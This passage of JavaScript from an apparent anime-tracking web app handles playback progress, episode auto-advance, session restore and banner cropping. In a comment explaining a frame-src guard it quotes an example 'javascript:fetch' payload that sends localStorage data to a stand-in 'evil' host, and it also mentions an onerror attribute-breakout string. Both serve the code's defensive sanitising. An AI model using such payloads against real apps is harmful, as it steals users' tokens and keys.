    if(got!==want&&!got.endsWith('.'+want))return;
    const slug=slugFromURL(u,tpl);
    // Learn the name only. Adopting a whole new template, or renaming the show
    // the way the paste flow does, are things that should happen because someone
    // chose them — not silently, mid-episode, off a page we didn't look at.
    if(!slug||slug===a.srcSlug)return;
    a.srcSlug=slug; setLearnedSlug(a,slug,tpl);
    try{save();}catch(e){}
  }catch(e){}
}
window.wlNativePlayback=function(info){
  try{
    if(!info)return;
    if(info.frame)noteLiveURL(info.frame);
    const t=+info.t, d=+info.d;
    if(!isFinite(t)||!isFinite(d)||d<=60)return;   // adverts and preview clips aren't episodes
    // Several frames can report at once — a pre-roll in one, the episode in
    // another. Once a duration is established for this episode, a report that
    // disagrees by more than a quarter is a different piece of media, not this
    // one seeking. Keep the longest; it's the episode.
    if(_rp.ep===pvWatchEp&&_rp.d&&Math.abs(d-_rp.d)>_rp.d*0.25){ if(d<_rp.d)return; }
    if(_rp.ep!==pvWatchEp){_rp={at:0,t:0,d:0,paused:true,ep:pvWatchEp||0};}   // new episode, new clock
    _rp.at=Date.now();_rp.t=t;_rp.d=d;_rp.paused=!!info.paused;
    publishPlaybackSync(t,info.paused);
    // A frame that is playing a 20-minute video has rendered, is not blocked, and
    // is not a verification gate. The blank-frame panel is driven by a timer and
    // a load event, and the code already notes a load event "proves nothing about
    // whether the SITE rendered". This does. Take the panel down and bank the
    // success, instead of asking someone watching an episode whether it's blank.
    try{
      const box=document.getElementById('pvBlocked');
      if(box&&box.classList.contains('on'))box.classList.remove('on');
      clearTimeout(_pvBlockT);
      if(!_rp.proved){_rp.proved=1;const h=currentWatchHost();if(h)noteFrame(h,true);noteSubLagSession(pvReturnId,pvWatchEp,true);}
    }catch(e){}
    if(!pvReturnId||!pvWatchEp)return;
    const a=anime.find(x=>x.id===pvReturnId);
    if(!a||kindOf(a)!=='watch')return;
    // Where you actually got to, kept on the item so it survives the app being
    // killed and rides the ordinary sync to your other devices. Only mid-episode
    // is worth keeping: the first minute is titles, and the last stretch means
    // you finished, which the episode number already records.
    if(t>60&&t<d*RP_DONE){
      _posWrite(a.id,pvWatchEp,t,d);        // cheap, every report — survives a kill
      if(Math.abs((a.pos||0)-t)>15||a.posEp!==pvWatchEp)_posDirty=true;
      a.pos=Math.round(t);a.posOf=Math.round(d);a.posEp=pvWatchEp;a.posAt=Date.now();
    }else if(a.pos&&a.posEp===pvWatchEp&&t>=d*RP_DONE){
      delete a.pos;delete a.posOf;delete a.posEp;delete a.posAt;_posDirty=true;_posClear();
    }
    const total=a.epTotal||0;
    if(t/d<RP_DONE||t<RP_MIN_WATCH)return;
    if(pvWatchEp<=(a.ep||0))return;                 // already banked
    applyWatched(pvReturnId,pvWatchEp);
    const done=pvWatchEp;
    if(total&&pvWatchEp>=total){try{if(!nativeFullscreen())toast('Finished '+a.title);}catch(e){}return;}
    pvWatchEp=done+1;pvOpenTime=Date.now();_rp.ep=pvWatchEp;pvSetResume(0);
    const el=document.getElementById('pvTitle');
    if(el)el.innerHTML=escH(a.title)+' <span class="pv-ep">Ep '+pvWatchEp+'</span>';
    savePvSession(pvReturnId,pvWatchEp,'watch');
    renderPvNav(a);
    try{if(!nativeFullscreen())toast('Ep '+done+' watched');}catch(e){}
  }catch(e){}
};
// ─── FOLLOWING ALONG INSIDE THE FRAME ────────────────────────────────────────
// Hardly anyone presses "Mark watched & next" — they use the source site's own
// next-episode link, and progress silently falls behind by however many episodes
// they got through.
//
// We cannot read the address the frame is on. It is another origin, and the
// browser will not hand its URL over to us at all — the same rule that stops us
// telling a blocked frame from one that's still loading. No amount of code gets
// around it.
//
// What we CAN see is that the frame navigated, and how long they'd been sitting
// on the episode when it did. A navigation that lands after most of an episode
// has played is someone finishing and moving on, so bank that episode and follow
// them to the next one. A navigation that lands two minutes in is an advert, a
// redirect or a server switch, and is ignored.
//
// Sites whose player swaps episodes without navigating (single-page readers and
// players) fire nothing at all — those are settled up from total time in the
// player when it closes, in closePlayer().
let _pvOwnNav=true;
function pvEpLenMs(a){return Math.max(6,Math.min(90,(a&&a.dur)||24))*60*1000;}
// Time on one episode before a navigation reads as "moved on" rather than "advert".
function pvMovedOnMs(a){return Math.max(5*60*1000,Math.round(pvEpLenMs(a)*0.6));}
// How far they'd have got in `elapsed`, starting from `ep`. The first episode is
// covered by the existing auto-mark threshold; every further full episode-length
// on top of it is another one watched.
// Time alone can lie — a player left open with the phone in a pocket looks
// identical to a binge. Following along in-frame has no such problem (it needs a
// real navigation), so this is only the fallback for players that never
// navigate, and it is capped: at worst it overshoots by PV_TIME_MAX, which the
// Undo on the confirmation bar takes back in one tap.
const PV_TIME_MAX=3;
// Reading gets no time-based fallback: a chapter has no length, so minutes in
// the reader say nothing about how many you got through. Navigation is the whole
// signal — but readers that paginate page-by-page navigate constantly, so a
// chapter only counts once you've been on it long enough to have actually read
// one. Below that it's a page turn, a redirect, or the wrong chapter.
const PV_READ_MS=90*1000;        // on one chapter this long → read it
const PV_READ_PEEK_MS=45*1000;   // under this → said nothing, they were just looking
let _pvReadFrom=null;
function pvReached(a,ep,elapsed){
  const extra=Math.min(PV_TIME_MAX,Math.max(0,Math.floor(elapsed/pvEpLenMs(a))-1));
  const n=ep+extra;
  return a.epTotal?Math.min(n,a.epTotal):n;
}
function pvFrameNavigated(){
  if(_pvOwnNav){_pvOwnNav=false;return;}          // that load was one we asked for
  if(!pvReturnId||!pvWatchEp)return;
  const a=anime.find(x=>x.id===pvReturnId); if(!a)return;
  const read=kindOf(a)==='read';
  const total=a.epTotal||0;
  if(read?(total&&pvWatchEp>=total):(!total||pvWatchEp>=total))return;
  // A measurement is running — it decides, and a navigation is just a navigation.
  if(!read&&realPlaybackLive())return;
  const dwell=pvOpenTime?Date.now()-pvOpenTime:0;
  if(dwell<(read?PV_READ_MS:pvMovedOnMs(a)))return;   // a page turn / an advert, not the next one
  applyWatched(pvReturnId,pvWatchEp);
  const done=pvWatchEp;
  pvWatchEp=done+1;
  pvSetResume(0);                                 // the next episode is not this one's resume point
  pvOpenTime=Date.now();                          // the next one earns its own clock
  const t=document.getElementById('pvTitle');
  if(t)t.innerHTML=escH(a.title)+' <span class="pv-ep">'+(read?'Ch ':'Ep ')+pvWatchEp+'</span>';
  savePvSession(pvReturnId,pvWatchEp,read?'read':'watch');
  renderPvNav(a);
  // Nothing here interrupts playback — no reload, no focus taken. The toast is
  // skipped in native fullscreen, where it would not be visible anyway.
  try{if(!nativeFullscreen())toast((read?'Ch ':'Ep ')+done+(read?' read':' watched')+' \u00b7 following you to '+(read?'Ch ':'Ep ')+pvWatchEp);}catch(e){}
}
// Every src we assign is ours; the next load after it is not the user navigating.
// Intercepting the property covers all eleven call sites at once, including the
// retry, the in-frame search and the about:blank on close.
// The player's frame is sandboxed "allow-scripts allow-same-origin", which the
// spec is explicit about: those two together are not a barrier. So whatever ends
// up in its src runs with this origin's powers — the list, the sync code, the AI
// key, the admin token.
//
// A source is not always something the user typed. Accepting a shared setup
// copies a stranger's source template in, and "javascript:fetch('https://evil/?d='
// + localStorage.getItem(...))" is a valid string to put in a text field. Every
// setter is guarded below, but setters can be added and missed; this is the one
// place every frame load has to pass through, so it is the guarantee rather than
// the reminder.
function safeFrameSrc(v){
  const u=String(v==null?'':v).trim();
  if(!u||u==='about:blank')return 'about:blank';
  return /^https?:\/\//i.test(u)?u:'about:blank';
}
(function pvWatchFrameNav(){
  const f=document.getElementById('pvFrame'); if(!f)return;
  try{
    const d=Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype,'src');
    Object.defineProperty(f,'src',{configurable:true,
      get(){return d.get.call(f);},
      set(v){
        const safe=safeFrameSrc(v);
        if(safe!=='about:blank'&&safe!==String(v).trim()){}
        if(safe==='about:blank'&&String(v||'').trim()&&String(v).trim()!=='about:blank'){
          try{logProblem('security','refused a non-web address in the player',String(v).slice(0,80));}catch(e){}
        }
        _pvOwnNav=true;d.set.call(f,safe);
      }});
  }catch(e){}
  f.addEventListener('load',()=>{try{pvFrameNavigated();}catch(e){}});
})();

// ─── LIVE PLAYER RESUME — survive an iOS PWA reload/kill mid-stream ───────────
// An installed PWA is purged from memory when you background it (go Home, or exit
// fullscreen). Returning reloads the app from scratch, so the open player — pure
// in-memory state — would vanish and you'd have to re-find the episode. We stash
// the active session and re-open it on the next load, back on the same episode.
// The exact second is the streaming site's own resume (cross-origin, unreadable),
// but landing back on the same episode is what lets that resume kick in.
const PV_ACTIVE='pv_active';
const PV_FRESH_MS=6*60*60*1000;   // only spring it back within ~6h; older = stale
function savePvSession(id,ep,kind){
  try{localStorage.setItem(PV_ACTIVE,JSON.stringify({id,ep:ep||0,kind,t:pvOpenTime||Date.now()}));}catch{}
}
function clearPvSession(){try{localStorage.removeItem(PV_ACTIVE);}catch{}}
function restorePlayer(){
  let s;try{s=JSON.parse(localStorage.getItem(PV_ACTIVE)||'null');}catch{}
  if(!s||!s.id||document.getElementById('playerView').classList.contains('on'))return;
  if(!s.t||Date.now()-s.t>PV_FRESH_MS){clearPvSession();return;}   // too old to spring on them
  const a=anime.find(x=>x.id===s.id);
  if(!a){clearPvSession();return;}
  if(String(s.kind||'').indexOf('yt:')===0){ playYouTube(String(s.kind).slice(3),s.id,s.ep); return; }
  if(s.kind==='read'){
    if(kindOf(a)!=='read'){clearPvSession();return;}
    readManga(s.id,s.ep||0).then(()=>{if(pvReturnId===s.id&&s.t){pvOpenTime=s.t;}}).catch(()=>{});
    return;
  }
  if(kindOf(a)!=='watch'||!a.aniId){clearPvSession();return;}
  watchAnime(s.id);
  if(pvReturnId===s.id){pvOpenTime=s.t;savePvSession(s.id,pvWatchEp,'watch');}   // keep the original clock so a long watch still auto-marks
}
// Services that stream free, for good — no paid tiers (Crunchyroll ended its
// free tier in 2026; HIDIVE is paid — both excluded). WatchList opens the site's
// search for your exact title in the browser (these services DRM / block framing).
// NO BUILT-IN SERVICES. His call, in his words: "aint no one wants no roku or
// anything, just keep it as a smart link thing ONLY, then they can put wtv they
// want and itll work 100%". The eight presets that used to sit here (Roku
// Channel, Pluto TV, VIZ's channel, Peacock and the rest) were a menu nobody
// asked for, and they were hidden by the first-run seed anyway, which is how the
// Watch sheet came to be empty for everybody.
//
// What stays is the machinery, which is the part that matters: a site the person
// adds themselves becomes a working link for every title through
// customServiceURL -- a template with {title}/{ep} tokens gets them filled, and a
// bare domain goes through the app's own search-URL builder. Nothing to curate,
// nothing to hide, and it works for whatever they paste.
const WATCH_PRESETS=[];
// The free fallback Watch uses when you haven't set a source. It has to respect
// the hidden list: hiding a site and then watching the app send you there anyway
// is the app overruling you. Falls through to the next unhidden preset, and only
// back to the first if somehow everything is hidden.
function freeDefault(){
  const p=WATCH_PRESETS.find(x=>!isHiddenSrc(x.name));
  if(p)return p;
  // Everything built-in is hidden. Fall to a site they added; if there's none,
  // return nothing rather than quietly reinstating a preset they rejected —
  // Watch then asks them to pick, which is the honest outcome.
  // On the web build the shipped default comes BEFORE a site somebody once added:
  // an added site that addresses shows by an id of its own (Miruro, Reanime) can
  // only reach a search or a dead page, and was winning just by being first.
  if(V1_PUBLIC){const net0=netSources().filter(s=>!isHiddenSrc(s.name))[0];if(net0)return {name:net0.name,url:net0.url};}
  const mine=customServices().filter(x=>!hiddenSrc().includes(srcKey(x.name)))[0];
  if(mine)return {name:mine.name,url:mine.url};
  // AND THE ONE EVERY WEB DEVICE ALREADY HAS. routeFree() opens netSources()[0]
  // when nothing else is chosen -- that is what makes Watch work out of the box
  // -- but this function did not know about it, so the Sources screen greeted a
  // fresh device with "Watch has nowhere to go yet. Nothing is set up for you,
  // on purpose", while pressing Watch went straight to Miruro. The screen that
  // explains the feature was the one place saying it did not exist.
  //
  // netSources() is empty on the native build by design, so nothing changes
  // there: that build really does have nowhere to go until you add a site.
  const net=netSources().filter(s=>!isHiddenSrc(s.name))[0];
  return net?{name:net.name,url:net.url}:null;
}
// ── Official-app only: "Open in [Service]" ──────────────────────────────────
// The public web build uses ONLY the free sources above. The official app
// adds this: the user ticks the paid services they personally subscribe to, and
// Watch hands off — via the native openurl bridge — into that service's own iPhone
// app (universal link), where they're already signed in. We never see a password
// and never host video: no streaming service lets a third party play its content,
// so the only workable move is to open THEIR app. Neither build hosts video.
const PAID_SERVICES=[
  {id:'crunchyroll',name:'Crunchyroll', url:'https://www.crunchyroll.com/search?q={title}'},
  {id:'netflix',    name:'Netflix',     url:'https://www.netflix.com/search?q={title}'},
  {id:'hidive',     name:'HIDIVE',      url:'https://www.hidive.com/search?q={title}'},
  {id:'hulu',       name:'Hulu',        url:'https://www.hulu.com/search?q={title}'},
  {id:'disney',     name:'Disney+',     url:'https://www.disneyplus.com/search?q={title}'},
  {id:'max',        name:'Max',         url:'https://play.max.com/search?q={title}'},
  {id:'prime',      name:'Prime Video', url:'https://www.primevideo.com/search/ref=atv_nb_sr?phrase={title}'},
  {id:'appletv',    name:'Apple TV',    url:'https://tv.apple.com/search?term={title}'},
];
function escH(s){return String(s==null?'':s).replace(/[&<>"]/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'}[c]));}
// Image URLs can arrive from OTHER people (friend recs, party queue/now-playing). If one
// is dropped into src="${...}" or url('${...}') raw, a value like  x" onerror="…  breaks
// out and runs script in your browser. Allow only real image URLs with no breakout chars.
// A cover URL that 404s used to be DELETED from the page, which leaves a hole
// exactly the size of a poster. That is why a library with a few unmatched
// titles reads as broken rather than incomplete — the card is not showing a
// placeholder, it is showing nothing at all. Swap in the same initial-letter
// tile the no-image path already uses, so a missing cover looks like a decision.
// ─── WHERE THE PICTURE ACTUALLY IS ──────────────────────────────────────────
// Banners are cropped hard: a 16:9-ish source shown at 3.4:1 on a desktop hero,
// or 2.6:1 on a phone. With a fixed object-position that crop is a guess, and
// the guess is wrong often enough that heads get cut off — which is exactly what
// you notice, because a face is the thing you were looking at.
//
// So look at the image and find where its content is. Draw it small, measure how
// much detail sits in each row and column (neighbouring-pixel difference — flat
// sky scores nothing, a face and its edges score a lot), and take the weighted
// centre of that. Clamped well inside the frame, because an object-position at
// the extreme is a different way to cut something off.
//
// Best-effort by design: it needs CORS to read pixels, so it runs on a SEPARATE
// image and never touches the one being displayed. If it fails, nothing changes.
const FOCAL_KEY='art_focal';
function focalMap(){try{const v=JSON.parse(localStorage.getItem(FOCAL_KEY)||'{}');return (v&&typeof v==='object')?v:{};}catch(e){return{};}}
function saveFocal(m){try{const k=Object.keys(m);if(k.length>400)k.slice(0,k.length-400).forEach(x=>delete m[x]);localStorage.setItem(FOCAL_KEY,JSON.stringify(m));}catch(e){}}
function focalKey(u){return String(u||'').slice(-70);}
function computeFocal(url){
  return new Promise(res=>{
    const img=new Image();
    img.crossOrigin='anonymous';
    img.onload=()=>{
      try{
        const W=64,H=Math.max(16,Math.round(64*img.height/img.width));
        const c=document.createElement('canvas');c.width=W;c.height=H;
        const g=c.getContext('2d',{willReadFrequently:true});
        g.drawImage(img,0,0,W,H);
        const d=g.getImageData(0,0,W,H).data;
        const lum=new Float32Array(W*H);
        for(let i=0,p=0;i<d.length;i+=4,p++)lum[p]=0.2126*d[i]+0.7152*d[i+1]+0.0722*d[i+2];
        const cx=new Float32Array(W),cy=new Float32Array(H);
        for(let y=1;y<H;y++)for(let x=1;x<W;x++){
          const i=y*W+x;
          const e=Math.abs(lum[i]-lum[i-1])+Math.abs(lum[i]-lum[i-W]);
          cx[x]+=e;cy[y]+=e;
        }
        const mid=(arr,n)=>{
          let tot=0;for(let i=0;i<n;i++)tot+=arr[i];
          if(!tot)return 0.5;
          let run=0;for(let i=0;i<n;i++){run+=arr[i];if(run>=tot/2)return i/(n-1);}
          return 0.5;
        };
        // Clamp: an object-position at 0% or 100% pins the picture to an edge,
        // which is its own kind of cut-off.
        const cl=v=>Math.round(Math.min(0.78,Math.max(0.22,v))*100);
        res({x:cl(mid(cx,W)),y:cl(mid(cy,H))});
      }catch(e){res(null);}
    };
    img.onerror=()=>res(null);
    img.src=url;
  });
}
// Called after a render. Anything marked as a backdrop gets its focal point —
// from cache if we have it, computed once if not. Covers are untouched: they are
// already cropped to the exact shape they are shown at, so there is nothing to
// choose.
let _focalBusy=false;
async function tuneBackdrops(){
  if(_focalBusy)return; _focalBusy=true;
  try{
    const map=focalMap(); let dirty=false;
    const els=document.querySelectorAll('img.hero-bg-img,img.dt-banner-img,img.rz-img');
    for(const el of els){
      const url=el.currentSrc||el.src; if(!url||url.indexOf('data:')===0)continue;
      const k=focalKey(url);
      if(map[k]){el.style.objectPosition=map[k];continue;}
      const f=await computeFocal(url);
      if(!f)continue;
      map[k]=f.x+'% '+f.y+'%'; dirty=true;
      el.style.objectPosition=map[k];
    }
    if(dirty)saveFocal(map);
  }catch(e){}
  _focalBusy=false;
}
